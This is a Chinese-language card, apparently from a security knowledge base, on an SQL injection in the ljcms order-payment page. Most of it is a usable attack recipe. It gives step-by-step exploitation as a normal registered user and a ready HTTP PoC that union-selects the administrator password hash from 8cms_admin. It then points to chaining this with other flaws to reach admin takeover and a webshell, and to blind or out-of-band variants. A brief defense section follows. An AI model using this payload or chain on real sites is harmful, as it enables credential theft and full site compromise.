---
id: web-generic-sqli-ljcms-user-orderpay-ordernum-id-injection
title: ljcms 前台订单页 orderpay 的 id 直接拼进 SQL：注册用户 union select 读 8cms_admin 密码
type: scenario
domain: web
path: web/generic/sqli
technique: ljcms-orderpay-id-union-injection
tags:
- web
- sqli
- cms
- php
- union-based
- ljcms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V901
  verified_at: '2026-11-17T11:54:59+08:00'
  notes: 已对照原文与图8-9核对：source/control/index/user.php control_orderpay() 中 checkLogin 后 $id=$_REQUEST['id'] 直拼 select * from 8cms_order where ordernum=$id（图8），注册普通用户后提交 id=0 union select 1,(select password from 8cms_admin),3,...,21，订单信息页回显（订单编号字段出现 e10adc3949ba59abbe56e057f20f883e 哈希，图9），21 列与卡片一致；原文未给受影响版本，留空合理。未实测。
url: /docs/web/generic/sqli/web-generic-sqli-ljcms-user-orderpay-ordernum-id-injection/
draft: false
kb_aliases:
- ljcms SQL 注入
- index.php?c=user&a=orderpay
- 8cms_order ordernum 注入
- ljcms union select 管理员密码
---

## 一句话结论

ljcms 前台用户中心订单支付页 `index.php?c=user&a=orderpay` 的 `control_orderpay()` 直接把 `$_REQUEST['id']` 拼进 `select * from 8cms_order where ordernum=$id`，任意注册并登录的普通用户提交 `id=0 union select 1,(select password from 8cms_admin),3,...` 即可在订单信息回显中读出管理员密码哈希，进而登录后台接管站点。

## 原理

- **注入点**：`source/control/index/user.php`（用户中心控制器）的 `control_orderpay()` 中 `$id=$_REQUEST['id'];`，随后 `$order_info=parent::obj->fetch_first("select * from 8cms_order where ordernum=$id")`。
- **为什么可注入**：`$_REQUEST` 同时接收 GET/POST，`$id` 未做 `intval`/引号包裹/预处理，`ordernum=$id` 直接进入 SQL；前端表单以 POST 传 `id`，攻击者可任意改写。
- **为什么普通用户可打**：orderpay 是前台注册用户可访问的订单支付页面，先校验登录即可进入；SQL 执行使用同一数据库账户，`8cms_admin` 与订单表同库，具备 SELECT 权限即可 union 读取。
- **回显位置**：订单信息模板把查询结果的字段渲染到页面（订单编号、商品名称、单价、数量、价格、时间、状态等），union 的第 2 列等字段会出现在页面对应位置，构成有回显注入。
- **列数**：按订单表列数构造 union（原文载荷 union 到第 21 列），`id=0` 使原查询无结果，页面直接展示 union 行。

## 触发条件

- 目标为存在该订单页代码的 ljcms 版本，`/index.php?c=user&a=orderpay` 可达。
- 攻击者能注册或已拥有普通前台用户账号并登录（原文即注册普通用户后测试）。
- 数据库用户对 `8cms_admin` 等库表有读取权限（默认同库同账户成立）。

## 利用步骤

1. 在前台注册普通用户并登录，进入用户中心订单支付/详情页，抓到 `index.php?c=user&a=orderpay` 的 POST 请求（参数 `id`）。
2. 用 `order by` 或逐步增减 union 列数确定列数（原文为 21 列）。
3. 构造 `id=0 union select 1,(select password from 8cms_admin),3,4,...,21`，提交后从订单信息字段读取管理员密码哈希。
4. 破解哈希或结合同 CMS 其它漏洞（如 OA 上传）登录后台，进一步模板注入 GetShell，见关联卡。
5. 也可继续 union 读 `8cms_order` 收货信息、其他用户数据等敏感字段。

## PoC

```http
POST /index.php?c=user&a=orderpay HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<普通用户会话>

id=0 union select 1,(select password from 8cms_admin),3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21
```

响应订单信息中即可看到 `8cms_admin.password` 的值。

## 变体与关联

- 同 CMS 的 OA Popup 上传可直接落 PHP，见 [[web-generic-file-upload-ljcms-oa-popup-upload-php-webshell]]；后台模板编辑 Smarty 注入见 [[web-generic-ssti-ljcms-admin-template-smarty-file-put-contents]]。
- 变体：其它控制器（如 `article`、`sale`、`oa`、`wap` 目录下）也存在类似 `$_REQUEST` 直拼，原文称"还有其他的地方可以注入"；审计时搜 `fetch_first(`/`query(` 中拼接的 `$_REQUEST`/`$_GET`/`$_POST`。
- 变体：无回显位置可用报错/时间/布尔盲注，或 DNSlog 带外。

## 检测与防御

- 代码层：`ordernum` 强制 `intval` 或使用预处理绑定参数，禁止字符串拼接 SQL。
- 数据层：Web 数据库账户最小权限，禁止跨业务表 SELECT；管理员密码使用强哈希并定期轮换。
- 流量层：监控订单页 `id` 参数中的 `union/select/order by/and 1=1` 等特征，WAF 规则覆盖 POST `$_REQUEST` 参数。
- 账号层：限制前台注册滥用，订单接口加频率限制与登录态校验外的归属校验（只能查自己的订单）。
